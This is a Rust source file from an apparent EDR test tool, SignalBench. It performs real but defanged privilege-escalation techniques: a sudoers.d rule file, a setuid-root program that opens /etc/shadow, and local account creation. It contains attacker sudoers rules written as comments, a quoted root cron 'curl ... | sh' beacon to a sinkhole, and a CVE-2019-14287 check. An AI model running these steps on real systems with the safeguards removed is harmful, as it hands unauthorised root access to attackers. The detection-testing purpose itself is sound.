// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

use crate::config::TechniqueConfig;
use crate::safety::run_record;
use crate::techniques::container_escape::{
    log_privesc_verification_with_baseline, privesc_marker, verify_command,
};
use crate::techniques::accounts::{
    account_listed, account_password, as_user, plain_account_name, put_back_shadow_backups,
    remove_account, save_shadow_backups, set_password_and_lock, unused_uid, AccountTools,
};
use crate::techniques::container_escape::{
    docker_image_present, remove_pulled_image, DOCKER_LIMIT,
};
use crate::utils::bounded::Command;
use crate::utils::run_files::{
    install_new_file, list_change, private_run_dir, remove_artifacts, restore_saved, save_for_restore,
    trusted_program, undo_failed_run, write_private, RunLog,
};
use crate::utils::shell_line;
use crate::techniques::persistence::SHADOW_UTILS_BACKUPS;
use crate::techniques::{AttackTechnique, Matrix, SimulationResult, Technique, TechniqueParameter};
use crate::techniques::{CleanupFuture, ExecuteFuture};
use crate::utils::subprocess::cleanup_scope;
use async_trait::async_trait;
use log::{info, warn};
use std::fs;
use std::io::Write;
use std::path::Path;
use uuid::Uuid;

/// T1548.003's default target user (val110 PKC-20): the operator behind
/// sudo when there is one, not root -- a NOPASSWD rule for root proves
/// nothing, and `sudo -n id -u` as root returns 0 whatever the rule says.
/// A name that cannot go into a sudoers file as it is (`CORP\\alice`, on a
/// server joined to Active Directory) is no reason to fail: it was not asked
/// for.
pub fn default_sudoers_target(sudo_user: Option<&str>, current: &str) -> String {
    match sudo_user {
        Some(u) if u.is_empty() || u == "root" => current.to_string(),
        Some(u) if !plain_account_name(u) => {
            warn!("SUDO_USER {u:?} is not a plain account name: the rule names {current}");
            current.to_string()
        }
        Some(u) => u.to_string(),
        None => current.to_string(),
    }
}

/// How T1548.003 verifies the new rule: run `sudo -n id -u` AS the target
/// user (runuser), so a 0 really comes from the sudoers change.  For root
/// the check is a baseline only.  Returns (program, args, target_is_root).
pub fn sudoers_verify_plan(target: &str) -> (&'static str, Vec<String>, bool) {
    if target == "root" {
        ("sudo", vec!["-n".into(), "id".into(), "-u".into()], true)
    } else {
        (
            "runuser",
            ["-u", target, "--", "sudo", "-n", "id", "-u"]
                .iter()
                .map(|s| s.to_string())
                .collect(),
            false,
        )
    }
}

/// What `sudo -n -u#-1` / `-u#4294967295` answered (CVE-2019-14287).
#[derive(Debug, PartialEq, Eq)]
pub enum SudoUidVerdict {
    Vulnerable,
    Protected,
    Unknown,
}

/// Classify a sudo -u#-1 answer (val110 PKC-21: a patched sudo's
/// "unknown user #-1" was reported as UNKNOWN).
pub fn classify_sudo_uid_response(exit_code: i32, stdout: &str, stderr: &str) -> SudoUidVerdict {
    if exit_code == 0 && stdout.contains("uid=0") {
        SudoUidVerdict::Vulnerable
    } else if stderr.contains("not allowed")
        || stderr.contains("permission denied")
        || stderr.contains("password is required")
        || stderr.contains("no tty present")
        || stderr.contains("unknown user")
        || (exit_code == 1 && !stdout.contains("uid=0"))
    {
        SudoUidVerdict::Protected
    } else {
        SudoUidVerdict::Unknown
    }
}

/// The T1068 cron beacon (val110 PKC-05).  It used to be appended to EVERY
/// writable file in /etc/cron.d and /var/spool/cron -- package files and
/// user crontabs -- as `* * * * * root /bin/sh -c 'curl ... | sh'`, so a
/// minute tick inside the run had cron fetch whatever the DNS-resolved
/// sinkhole served and run it as root.  Now it lives in the technique's own
/// /etc/cron.d file, is scheduled for 31 February (cron never runs it), and
/// discards what it fetches instead of piping it to a shell.
pub fn cron_beacon_line(sinkhole: &str, marker: &str) -> String {
    format!(
        "0 0 31 2 * root /bin/sh -c 'curl -s http://{sinkhole}/sb-{marker} -o /dev/null' # signalbench-{marker}\n"
    )
}

/// Where T1548.003 installs its rule.
const SUDOERS_RULE_FILE: &str = "/etc/sudoers.d/99-signalbench-test";
/// The rule file's first line: how a later run knows its own leftover.
const SUDOERS_HEADER: &str = "# Added by SignalBench - GoCortex.io - FOR TESTING ONLY";

/// T1548.003's sudoers file.  The rules in force grant nothing worth
/// having: the target user may run id and whoami as root without a password
/// (what the technique itself runs to prove the rule), and www-data
/// /bin/true.  The rules an attacker would write -- NOPASSWD: ALL, and
/// python3 as root for the web server's account -- are there as comments,
/// for content rules to match; in force, whoever ran code as either account
/// had root for as long as the run lasted, and for good with --no-cleanup.
pub fn sudoers_rules(username: &str) -> String {
    format!(
        "{SUDOERS_HEADER}\n\
         # MITRE ATT&CK Technique: T1548.003 - Sudoers Modification\n\
         # Timestamp: {}\n\
         # What an attacker adds (comments, not in force):\n\
         # {username} ALL=(ALL) NOPASSWD: ALL\n\
         # www-data ALL=(root) NOPASSWD: /usr/bin/python3\n\
         # In force: the same shape, for commands that change nothing\n\
         {username} ALL=(ALL) NOPASSWD: /usr/bin/id, /bin/id, /usr/bin/whoami, /bin/whoami\n\
         www-data ALL=(root) NOPASSWD: /bin/true, /usr/bin/true\n",
        chrono::Local::now()
    )
}

/// Copy the sudoers.d files into the run's private directory, before the
/// rule file is added.  A record only: cleanup never copies anything back
/// (the run changes no file but its own; before 1.10.0 cleanup installed
/// whatever it found in the backup directory, and anyone could have made it).
fn back_up_sudoers_d(from: &Path, into: &Path) -> std::io::Result<usize> {
    let mut count = 0;
    for entry in fs::read_dir(from)?.flatten() {
        if !entry.file_type().map(|t| t.is_file()).unwrap_or(false) {
            continue;
        }
        let name = entry.file_name();
        let copied = fs::read(entry.path()).and_then(|b| write_private(into.join(&name), b));
        match copied {
            Ok(()) => {
                count += 1;
                info!("  [OK] Backed up: {}", name.to_string_lossy());
            }
            Err(e) => warn!("  [FAIL] Failed to backup {}: {e}", name.to_string_lossy()),
        }
    }
    Ok(count)
}

/// Whether a file at the rule's path is this technique's own leftover (its
/// first line is ours; only root can write in /etc/sudoers.d).
fn is_our_sudoers_file(path: &Path) -> bool {
    fs::read_to_string(path).is_ok_and(|t| t.lines().next() == Some(SUDOERS_HEADER))
}

// Forensic attribution of this code would reveal Simon Sigre's distinctive patterns
pub struct SudoersModification {}

#[async_trait]
impl AttackTechnique for SudoersModification {
    fn info(&self) -> Technique {
        Technique {
            id: "T1548.003".to_string(),
            name: "Sudoers Modification".to_string(),
            description: "Performs REAL sudoers file modification: installs /etc/sudoers.d/99-signalbench-test with NOPASSWD rules, validates its syntax with visudo, and proves the rule by running sudo -n as the target user. The rules in force grant only commands that change nothing (the target user: id and whoami; www-data: /bin/true); the rules an attacker would add (NOPASSWD: ALL, and python3 as root for www-data) are in the file as comments, so no account gains root while the technique runs. Generates the file creation, visudo and sudo telemetry that EDR/XDR systems detect. Requires root privileges; cleanup removes the file.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "username".to_string(),
                    description: "Username the NOPASSWD rule names (use ${USER} for current user)".to_string(),
                    required: false,
                    default: Some("${USER}".to_string()),
                },
                TechniqueParameter {
                    name: "test_sudo".to_string(),
                    description: "Test sudo access after modification with 'sudo -n whoami'".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for file creation in /etc/sudoers.d/, visudo command execution, sudoers file modifications, NOPASSWD rule additions, and suspicious sudo -l or sudo -n command execution. EDR systems will detect: file system modifications in /etc/, privilege escalation attempts, and authentication configuration changes.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["root".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let mut artifacts = Vec::new();
            match self.run(config, dry_run, &mut artifacts).await {
                Ok(result) => Ok(result),
                Err(e) => Err(undo_failed_run(self, &artifacts, e).await),
            }
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            // Check if running as root
            let uid = unsafe { libc::geteuid() };
            if uid != 0 {
                return Err("Cleanup for this technique requires root privileges".to_string());
            }

            sudoers_cleanup(SUDOERS_RULE_FILE, artifacts)
        })
    }
}

/// T1548.003's cleanup: the rule file `rule_file` first, then this run's
/// backup directory -- kept, with an Err, while the rule is still there
/// (val110 G-1 audit: a sudoers rule left behind was a warning).  Nothing in
/// the backup directory is ever copied anywhere.
fn sudoers_cleanup(rule_file: &str, artifacts: &[String]) -> Result<(), String> {
    info!("Starting comprehensive sudoers modification cleanup");
    let backup = artifacts.iter().find_map(|a| a.strip_prefix("backup:"));
    if artifacts.iter().any(|a| a == rule_file) {
        info!("Removing sudoers file: {rule_file}");
        if let Err(e) = remove_artifacts(&[rule_file]) {
            let kept = backup.map(|d| format!(" (backup directory {d} kept)")).unwrap_or_default();
            return Err(format!("sudoers file not removed: {e}{kept}"));
        }
    }
    if let Some(dir) = backup {
        info!("Removing backup directory: {dir}");
        remove_artifacts(&[dir])
            .map_err(|e| format!("backup directory not removed: {e}"))?;
    }
    info!("[OK] Comprehensive sudoers modification cleanup completed");
    Ok(())
}

impl SudoersModification {
    async fn run(
        &self,
        config: &TechniqueConfig,
        dry_run: bool,
        artifacts: &mut Vec<String>,
    ) -> Result<SimulationResult, String> {
        let username = config
            .parameters
            .get("username")
            .cloned()
            .unwrap_or_else(|| "${USER}".to_string());
        let test_sudo = config
            .parameters
            .get("test_sudo")
            .is_none_or(|v| v.to_lowercase() == "true");

        // Replace ${USER} with the operator behind sudo (SUDO_USER), else
        // the current user
        let username = if username == "${USER}" {
            default_sudoers_target(std::env::var("SUDO_USER").ok().as_deref(), &whoami::username())
        } else {
            username
        };
        if !plain_account_name(&username) {
            return Err(format!("username {username:?} is not a plain account name"));
        }

        let sudoers_file = SUDOERS_RULE_FILE;
        let backup_base = "/tmp/signalbench_sudoers_backup";

        if dry_run {
            info!("[DRY RUN] Would perform REAL sudoers modification:");
            info!("[DRY RUN] - Backup /etc/sudoers.d/ to a private directory {backup_base}_<random>");
            info!("[DRY RUN] - Create {sudoers_file}");
            info!("[DRY RUN] - Rules in force: {username} may run id and whoami, www-data /bin/true (NOPASSWD)");
            info!("[DRY RUN] - Rules as comments: {username} ALL=(ALL) NOPASSWD: ALL; www-data ALL=(root) NOPASSWD: /usr/bin/python3");
            info!("[DRY RUN] - Validate syntax with visudo");
            info!("[DRY RUN] - Set permissions: chmod 440");
            if test_sudo {
                info!("[DRY RUN] - Test sudo access with: sudo -n whoami");
            }
            info!("[DRY RUN] - Would verify EUID via sudo -n id -u -> [VERIFIED] + [CRITICAL] Privilege escalation VERIFIED, or [UNVERIFIED]");
            return Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: format!("DRY RUN: Would perform REAL sudoers modification for {username}"),
                artifacts: vec![sudoers_file.to_string(), format!("backup:{backup_base}")],
                cleanup_required: false,
            });
        }

        // Check if running as root
        let uid = unsafe { libc::geteuid() };
        if uid != 0 {
            warn!("This technique requires root privileges for REAL sudoers modification");
            return Err(
                "This technique requires root privileges. Run with sudo or as root user."
                    .to_string(),
            );
        }
        // A file of the administrator's at that path is not ours to replace;
        // a leftover of an earlier run (--no-cleanup, a killed run) is.
        if fs::symlink_metadata(sudoers_file).is_ok() && !is_our_sudoers_file(Path::new(sudoers_file)) {
            return Err(format!("{sudoers_file} exists and is not SignalBench's: nothing changed"));
        }

        info!("Starting REAL sudoers modification - This will be detected by security tools!");
        info!("Target user: {username}");

        // The backup, and the rule file while visudo checks it, go in a
        // directory only this run has: under the predictable names used
        // before, another user could have made it first and filled it with
        // sudoers files for cleanup to install.
        let backup_dir = private_run_dir(backup_base)?;
        list_change(artifacts, format!("backup:{backup_dir}"));
        info!("[OK] Backup directory created: {backup_dir}");

        // List and backup existing /etc/sudoers.d/ files
        info!("Backing up existing /etc/sudoers.d/ files");
        let backup_count = back_up_sudoers_d(Path::new("/etc/sudoers.d"), Path::new(&backup_dir))
            .unwrap_or_else(|e| {
                warn!("/etc/sudoers.d: {e}");
                0
            });
        if backup_count > 0 {
            info!("[OK] Backed up {backup_count} existing sudoers.d files to {backup_dir}");
        } else {
            info!("[OK] No existing sudoers.d files to backup");
        }

        // Create the sudoers file, first where it is not in force
        info!("Creating sudoers configuration for {username}");
        let staging = format!("{backup_dir}/staging");
        fs::create_dir(&staging).map_err(|e| format!("{staging}: {e}"))?;
        let temp_file = format!("{staging}/signalbench_sudoers_temp");
        write_private(&temp_file, sudoers_rules(&username))
            .map_err(|e| format!("Failed to create temporary file: {e}"))?;
        info!("[OK] Created temporary sudoers file for validation");

        // Validate syntax using visudo
        info!("Validating sudoers syntax with visudo");
        let status = Command::new("visudo")
            .args(["-c", "-f", &temp_file])
            .output()
            .await
            .map_err(|e| format!("Failed to run visudo: {e}"))?;
        if !status.status.success() {
            let error_output = String::from_utf8_lossy(&status.stderr);
            return Err(format!("Sudoers syntax validation failed: {error_output}"));
        }
        info!("[OK] Sudoers syntax validation passed");

        // Move the validated file to /etc/sudoers.d/ -- cleanup's from here,
        // whatever becomes of mv
        info!("Installing sudoers file to {sudoers_file}");
        list_change(artifacts, sudoers_file.to_string());
        let status = Command::new("mv")
            .args([temp_file.as_str(), sudoers_file])
            .status()
            .await
            .map_err(|e| format!("Failed to move file to sudoers.d: {e}"))?;
        if !status.success() {
            return Err("Failed to install sudoers file to /etc/sudoers.d/".to_string());
        }
        info!("[OK] Sudoers file installed at {sudoers_file}");

        // Set correct permissions (440)
        info!("Setting permissions to 440 (r--r-----)");
        let status = Command::new("chmod")
            .args(["440", sudoers_file])
            .status()
            .await
            .map_err(|e| format!("Failed to set permissions: {e}"))?;
        if !status.success() {
            return Err("Failed to set correct permissions on sudoers file".to_string());
        }
        info!("[OK] Permissions set to 440");

        // Validate the installed file one more time
        info!("Final validation of installed sudoers file");
        let status = Command::new("visudo")
            .args(["-c", "-f", sudoers_file])
            .output()
            .await
            .map_err(|e| format!("Failed to run final visudo check: {e}"))?;
        if !status.status.success() {
            warn!("Final validation failed - removing sudoers file for safety!");
            let error_output = String::from_utf8_lossy(&status.stderr);
            return Err(format!("Final sudoers validation failed: {error_output}"));
        }
        info!("[OK] Final validation passed - sudoers file is active");

        // Optional - Test sudo access
        let mut test_result = String::new();
        if test_sudo {
            info!("Testing sudo access with 'sudo -n whoami'");
            let test_output = Command::new("sudo")
                .args(["-n", "-u", &username, "whoami"])
                .output()
                .await;

            match test_output {
                Ok(output) if output.status.success() => {
                    let whoami = String::from_utf8_lossy(&output.stdout);
                    info!("[OK] Sudo test SUCCESSFUL - executed as: {}", whoami.trim());
                    test_result =
                        format!("\n  [OK] Sudo test: SUCCESSFUL (whoami: {})", whoami.trim());
                }
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    warn!("[FAIL] Sudo test failed: {}", stderr.trim());
                    test_result = format!("\n  [FAIL] Sudo test: FAILED - {}", stderr.trim());
                }
                Err(e) => {
                    warn!("[FAIL] Sudo test error: {e}");
                    test_result = format!("\n  [FAIL] Sudo test: ERROR - {e}");
                }
            }
        }

        // Post-escalation EUID verification: `sudo -n id -u` run AS the
        // target user, so euid 0 proves the new rule (val110 PKC-20: as
        // root it returned 0 whatever the sudoers change did).
        let (verify_prog, verify_args, target_is_root) = sudoers_verify_plan(&username);
        info!(
            "[T1548.003] Verifying EUID via {verify_prog} {}",
            verify_args.join(" ")
        );
        let verify_args_ref: Vec<&str> = verify_args.iter().map(String::as_str).collect();
        let euid_result_1548_003 = verify_command(
            "T1548.003",
            verify_prog,
            &verify_args_ref,
            5000,
            |stdout| stdout.trim() == "0",
        )
        .await;
        log_privesc_verification_with_baseline("T1548.003", &euid_result_1548_003, target_is_root);
        let sudo_verify_marker = privesc_marker(&euid_result_1548_003, target_is_root);

        let success_message = format!(
            "Successfully performed REAL sudoers modification:\n  \
            [OK] Backed up {backup_count} existing files to {backup_dir}\n  \
            [OK] Created {sudoers_file}\n  \
            [OK] Added NOPASSWD rules in force only for harmless commands: {username} id and whoami, www-data /bin/true\n  \
            [OK] Wrote the attacker's rules as comments: {username} ALL=(ALL) NOPASSWD: ALL; www-data python3\n  \
            [OK] Validated syntax with visudo\n  \
            [OK] Set permissions: 440 (r--r-----)\n  \
            [OK] File is now ACTIVE{test_result}\n  \
            [OK] EUID verification: {sudo_verify_marker}"
        );
        info!("{success_message}");

        Ok(SimulationResult {
            technique_id: self.info().id,
            success: true,
            message: success_message,
            artifacts: artifacts.clone(),
            cleanup_required: true,
        })
    }
}

/// The program T1548.001 makes setuid root.  It opens /etc/shadow, which
/// proves the effective uid, and says how much it read -- never what: it
/// used to print the first line, root's password hash, to whoever ran it.
const SUID_TEST_SOURCE: &str = r#"/*
 * SignalBench SUID Test Binary - GoCortex.io
 * MITRE ATT&CK Technique: T1548.001 - SUID Binary Creation
 * FOR TESTING PURPOSES ONLY
 *
 * This binary attempts to read /etc/shadow to demonstrate privilege
 * escalation.  It never prints what it read.
 */

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <errno.h>
#include <string.h>

int main() {
    printf("=== SignalBench SUID Binary Test ===\n");
    printf("Real UID: %d, Effective UID: %d\n", getuid(), geteuid());
    printf("Real GID: %d, Effective GID: %d\n", getgid(), getegid());

    // Attempt to read /etc/shadow (requires root privileges)
    FILE *shadow_file = fopen("/etc/shadow", "r");

    if (shadow_file != NULL) {
        char buffer[256];
        size_t count = fread(buffer, 1, sizeof(buffer), shadow_file);
        memset(buffer, 0, sizeof(buffer));
        fclose(shadow_file);
        printf("\n[SUCCESS] Opened /etc/shadow - privilege escalation demonstrated!\n");
        printf("Read %zu bytes of it (not shown).\n", count);
        printf("\n[INFO] SUID binary successfully accessed privileged file.\n");
        return 0;
    } else {
        printf("\n[FAILED] Could not open /etc/shadow: %s\n", strerror(errno));
        printf("[INFO] SUID bit may not be set correctly or not running as root-owned binary.\n");
        return 1;
    }
}
"#;

pub struct SuidBinary {}

#[async_trait]
impl AttackTechnique for SuidBinary {
    // Compiles a C program into a SUID binary; without gcc there is no binary
    // and no exploit telemetry, and the technique hard-fails. Skip cleanly.
    fn required_tools(&self) -> Vec<&'static str> {
        vec!["gcc"]
    }

    fn info(&self) -> Technique {
        Technique {
            id: "T1548.001".to_string(),
            name: "SUID Binary Creation".to_string(),
            description: "Performs REAL SUID binary creation to demonstrate privilege escalation. This technique creates an actual compiled C binary (opens /etc/shadow and reports only how much it read), sets the SUID bit and a file capability, and runs it, generating binary creation and SUID chmod telemetry that EDR/XDR systems will detect. The binary is made in a private 0700 directory, /tmp/signalbench_suid_test_<random>/, so no other user can run it. Requires root privileges and includes comprehensive cleanup.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "test_execution".to_string(),
                    description: "Test execution of SUID binary to demonstrate privilege escalation".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for gcc compilation commands, new binary creation in /tmp/, SUID bit modifications (chmod u+s), file permission changes to 'rws', chown operations to root, and execution of newly created SUID binaries. EDR systems will detect: binary compilation events, SUID file system modifications, privilege escalation attempts, and unauthorised access to sensitive files like /etc/shadow.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["root".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let mut artifacts = Vec::new();
            match self.run(config, dry_run, &mut artifacts).await {
                Ok(result) => Ok(result),
                Err(e) => Err(undo_failed_run(self, &artifacts, e).await),
            }
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            // Check if running as root
            let uid = unsafe { libc::geteuid() };
            if uid != 0 {
                return Err("Cleanup for this technique requires root privileges".to_string());
            }

            info!("Starting comprehensive SUID binary cleanup");
            // The binary's bits come off first (safety measure), then its
            // directory goes; one left behind makes the cleanup an Err
            // (val110 G-1 audit).
            if let Some(binary) = artifacts.iter().find_map(|a| a.strip_prefix("binary:")) {
                if Path::new(binary).exists() {
                    info!("Removing SUID bit from binary: {binary}");
                    match Command::new("chmod").args(["u-s", binary]).status().await {
                        Ok(status) if status.success() => {
                            info!("[OK] Removed SUID bit from {binary}");
                        }
                        Ok(_) => warn!("[FAIL] Failed to remove SUID bit from {binary}"),
                        Err(e) => warn!("[FAIL] Error removing SUID bit: {e}"),
                    }

                    // Remove the setcap capability set during execute()
                    info!("Removing setcap capability from binary: {binary}");
                    match Command::new("setcap").args(["-r", binary]).status().await {
                        Ok(status) if status.success() => {
                            info!("[OK] Removed setcap capability from {binary}");
                        }
                        Ok(_) => {
                            warn!("[FAIL] Failed to remove setcap capability from {binary} (may not have had one)");
                        }
                        Err(e) => warn!("setcap not available for cleanup: {e}"),
                    }
                }
            }
            let dirs: Vec<&str> = artifacts.iter().filter_map(|a| a.strip_prefix("dir:")).collect();
            remove_artifacts(&dirs)
                .map_err(|e| format!("SUID binary directory not removed: {e}"))?;
            info!("[OK] Comprehensive SUID binary cleanup completed");
            Ok(())
        })
    }
}

impl SuidBinary {
    async fn run(
        &self,
        config: &TechniqueConfig,
        dry_run: bool,
        artifacts: &mut Vec<String>,
    ) -> Result<SimulationResult, String> {
        let test_execution = config
            .parameters
            .get("test_execution")
            .is_none_or(|v| v.to_lowercase() == "true");
        let base = "/tmp/signalbench_suid_test";

        if dry_run {
            let dir = format!("{base}_<random>");
            info!("[DRY RUN] Would perform REAL SUID binary creation in a private directory {dir} (0700):");
            info!("[DRY RUN] - Create C source: {dir}/signalbench_suid_test.c");
            info!("[DRY RUN] - Compile with gcc: gcc -o {dir}/signalbench_suid_test {dir}/signalbench_suid_test.c");
            info!("[DRY RUN] - Set SUID bit: chmod u+s {dir}/signalbench_suid_test");
            info!("[DRY RUN] - Change ownership: chown root:root {dir}/signalbench_suid_test");
            info!("[DRY RUN] - Verify SUID bit set (rws permissions)");
            if test_execution {
                info!("[DRY RUN] - Test execution to demonstrate privilege escalation");
            }
            info!("[DRY RUN] - Would verify EUID from binary output -> [VERIFIED] + [CRITICAL] Privilege escalation VERIFIED, or [UNVERIFIED]");
            return Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: "DRY RUN: Would perform REAL SUID binary creation with privilege escalation"
                    .to_string(),
                artifacts: vec![format!("dir:{base}")],
                cleanup_required: false,
            });
        }

        // Check if running as root
        let uid = unsafe { libc::geteuid() };
        if uid != 0 {
            warn!("This technique requires root privileges for REAL SUID binary creation");
            return Err(
                "This technique requires root privileges. Run with sudo or as root user."
                    .to_string(),
            );
        }

        info!("Starting REAL SUID binary creation - This will be detected by security tools!");

        // A setuid-root program at a fixed, open path was everyone's to run
        // for as long as the run lasted: it is made where only root can go.
        let dir = private_run_dir(base)?;
        list_change(artifacts, format!("dir:{dir}"));
        let source_file = format!("{dir}/signalbench_suid_test.c");
        let binary_file = format!("{dir}/signalbench_suid_test");

        // Create C source code with privileged operations
        info!("Creating C source code: {source_file}");
        write_private(&source_file, SUID_TEST_SOURCE)
            .map_err(|e| format!("Failed to create source file: {e}"))?;
        info!("[OK] Created C source file: {source_file}");

        // Compile the C source code using gcc
        info!("Compiling C source with gcc");
        list_change(artifacts, format!("binary:{binary_file}"));
        let compile_output = Command::new("gcc")
            .args(["-o", &binary_file, &source_file])
            .output()
            .await
            .map_err(|e| format!("Failed to execute gcc: {e}"))?;
        if !compile_output.status.success() {
            let stderr = String::from_utf8_lossy(&compile_output.stderr);
            return Err(format!("Compilation failed: {stderr}"));
        }
        if !Path::new(&binary_file).exists() {
            return Err(format!("Binary file was not created at {binary_file}"));
        }
        info!("[OK] Binary compiled successfully: {binary_file}");

        // Change ownership to root:root
        info!("Changing ownership to root:root");
        let status = Command::new("chown")
            .args(["root:root", &binary_file])
            .status()
            .await
            .map_err(|e| format!("Failed to change ownership: {e}"))?;
        if !status.success() {
            return Err("Failed to change ownership to root:root".to_string());
        }
        info!("[OK] Ownership changed to root:root");

        // Set SUID bit
        info!("Setting SUID bit (chmod u+s)");
        let status = Command::new("chmod")
            .args(["u+s", &binary_file])
            .status()
            .await
            .map_err(|e| format!("Failed to set SUID bit: {e}"))?;
        if !status.success() {
            return Err("Failed to set SUID bit".to_string());
        }
        info!("[OK] SUID bit set on binary");

        // Verify SUID bit is set
        info!("Verifying SUID bit with ls -la");
        let mut suid_seen = Err("ls did not show it".to_string());
        match Command::new("ls").args(["-la", &binary_file]).output().await {
            Ok(output) if output.status.success() => {
                let ls_result = String::from_utf8_lossy(&output.stdout);
                info!("Binary permissions: {}", ls_result.trim());
                // Check if 'rws' is present (SUID bit indicator)
                if ls_result.contains("rws") {
                    info!("[OK] SUID bit verified (rws permissions visible)");
                    suid_seen = Ok(());
                } else {
                    warn!("[FAIL] Warning: SUID bit may not be set correctly - 'rws' not found in permissions");
                }
            }
            _ => warn!("Could not verify SUID bit with ls"),
        }

        // Additional verification with stat
        if let Ok(output) = Command::new("stat").args(["-c", "%a %A", &binary_file]).output().await {
            if output.status.success() {
                let stat_result = String::from_utf8_lossy(&output.stdout);
                info!("Stat verification: {}", stat_result.trim());
            }
        }

        // Modern-distro alternative to SUID: file capabilities. Many
        // current distros restrict or flag SUID bits, so real privilege
        // escalation increasingly favours `setcap` on a binary instead
        // of (or alongside) the SUID bit itself.
        info!("Setting file capability (setcap cap_dac_read_search+ep) as SUID alternative");
        let setcap_done = match Command::new("setcap")
            .args(["cap_dac_read_search+ep", &binary_file])
            .status()
            .await
        {
            Ok(status) if status.success() => {
                info!("[OK] setcap cap_dac_read_search+ep set on binary");
                if let Ok(output) = Command::new("getcap").arg(&binary_file).output().await {
                    if output.status.success() {
                        let getcap_result = String::from_utf8_lossy(&output.stdout);
                        info!("Capability verification: {}", getcap_result.trim());
                    }
                }
                Ok(())
            }
            Ok(status) => Err(format!("setcap: {status} (the filesystem may have no file capabilities)")),
            Err(e) => Err(format!("setcap not run: {e}")),
        };
        if let Err(e) = &setcap_done {
            warn!("[FAIL] {e}");
        }

        // Post-escalation EUID verification via shared helpers: invoke the SUID binary
        // and check whether it ran with Effective UID: 0 in its output.
        info!("[T1548.001] Verifying EUID from SUID binary output");
        let mut euid_result_1548_001 = verify_command(
            "T1548.001",
            &binary_file,
            &[],
            5000,
            |stdout| {
                stdout.lines().any(|l| {
                    l.split("Effective UID:")
                        .nth(1)
                        .and_then(|s| s.trim().parse::<u32>().ok())
                        == Some(0)
                })
            },
        )
        .await;
        if euid_result_1548_001.verified {
            euid_result_1548_001.evidence = "SUID binary ran with Effective UID: 0".to_string();
        }
        // Run as root, a SUID binary always reports Effective UID 0: that
        // is a baseline, not an escalation (val110 PKC-20).
        let was_root_1548_001 = unsafe { libc::geteuid() } == 0;
        log_privesc_verification_with_baseline(
            "T1548.001",
            &euid_result_1548_001,
            was_root_1548_001,
        );
        let suid_verify_marker = privesc_marker(&euid_result_1548_001, was_root_1548_001);

        // Optional - Test execution
        let mut test_result = String::new();
        if test_execution {
            info!("Testing SUID binary execution to demonstrate privilege escalation");

            // Execute the SUID binary
            match Command::new(&binary_file).output().await {
                Ok(output) => {
                    let stdout = String::from_utf8_lossy(&output.stdout);
                    let stderr = String::from_utf8_lossy(&output.stderr);

                    if output.status.success() {
                        info!("[OK] SUID binary executed successfully");
                        test_result = "\n  [OK] Test execution: SUCCESS - Privilege escalation demonstrated\n  \
                            [OK] Binary successfully accessed /etc/shadow (contents not shown)".to_string();
                    } else {
                        warn!("[FAIL] SUID binary execution failed");
                        if !stderr.is_empty() {
                            warn!("Error output: {stderr}");
                        }
                        test_result = "\n  [FAIL] Test execution: FAILED - Binary ran but could not access privileged file".to_string();
                    }

                    if !stdout.is_empty() {
                        info!("Binary output: {stdout}");
                    }
                }
                Err(e) => {
                    warn!("[FAIL] Failed to execute SUID binary: {e}");
                    test_result = format!("\n  [FAIL] Test execution: ERROR - {e}");
                }
            }
        }

        let success_message = format!(
            "Successfully performed REAL SUID binary creation:\n  \
            [OK] Created C source file: {source_file}\n  \
            [OK] Compiled binary with gcc: {binary_file}\n  \
            [OK] Changed ownership to root:root\n  \
            [OK] Set SUID bit (chmod u+s)\n  \
            {}\n  \
            {}\n  \
            [OK] Only root can reach the binary (its directory is 0700){test_result}\n  \
            EUID verification: {suid_verify_marker}",
            step_line("Verified SUID bit set (rws permissions)", &suid_seen),
            step_line("Set setcap cap_dac_read_search+ep (SUID alternative)", &setcap_done),
        );
        info!("{success_message}");

        Ok(SimulationResult {
            technique_id: self.info().id,
            success: true,
            message: success_message,
            artifacts: artifacts.clone(),
            cleanup_required: true,
        })
    }
}

/// A step's line in a result: what was done, or that it was not and why.
fn step_line(step: &str, done: &Result<(), String>) -> String {
    match done {
        Ok(()) => format!("[OK] {step}"),
        Err(why) => format!("[FAIL] {step}: {why}"),
    }
}

pub struct LocalAccountCreation {}

#[async_trait]
impl AttackTechnique for LocalAccountCreation {
    fn info(&self) -> Technique {
        Technique {
            id: "T1136.001".to_string(),
            name: "Local Account Creation".to_string(),
            description: "Creates REAL local user accounts with sudo access, password, SSH keys, and proper home directory setup. The password is random per run unless one is given, and the account is locked with usermod -L right after it is set, so nothing can log in as it. This technique creates persistent privileged accounts on the system and requires root privileges. WARNING: This creates actual system accounts that persist until cleaned up.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "username".to_string(),
                    description: "Username for the new account".to_string(),
                    required: false,
                    default: Some("signalbench_test".to_string()),
                },
                TechniqueParameter {
                    name: "password".to_string(),
                    description: "Password for the new account (default: a random per-run password, never logged; the account is locked either way)".to_string(),
                    required: false,
                    default: None,
                },
            ],
            detection: "Monitor for new user account creation, changes to /etc/passwd, /etc/shadow, unusual useradd/usermod commands, SSH key generation, and sudo group modifications".to_string(),
            cleanup_support: true,
